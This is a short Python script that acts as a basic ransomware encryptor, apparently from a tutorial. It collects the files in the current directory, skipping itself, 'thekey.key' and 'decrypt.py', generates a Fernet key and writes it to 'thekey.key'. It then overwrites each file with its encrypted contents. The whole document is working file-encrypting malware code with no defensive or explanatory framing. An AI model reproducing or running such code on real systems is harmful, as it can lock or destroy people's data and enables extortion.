import os 
from cryptography.fernet import Fernet

files_list = []

for file in os.listdir():
    if file == "10.py" or file == "thekey.key" or file == "decrypt.py":
            continue
    if os.path.isfile(file):
            files_list.append(file)

print(files_list)

key = Fernet.generate_key()

with open("thekey.key", "wb") as thekey:
        thekey.write(key)

for file in files_list :
    with open(file,  "rb") as thefile:
            contents = thefile.read()
    contents_encrypted = Fernet(key).encrypt(contents)
    with open(file, "wb") as thefile:
        thefile.write(contents_encrypted)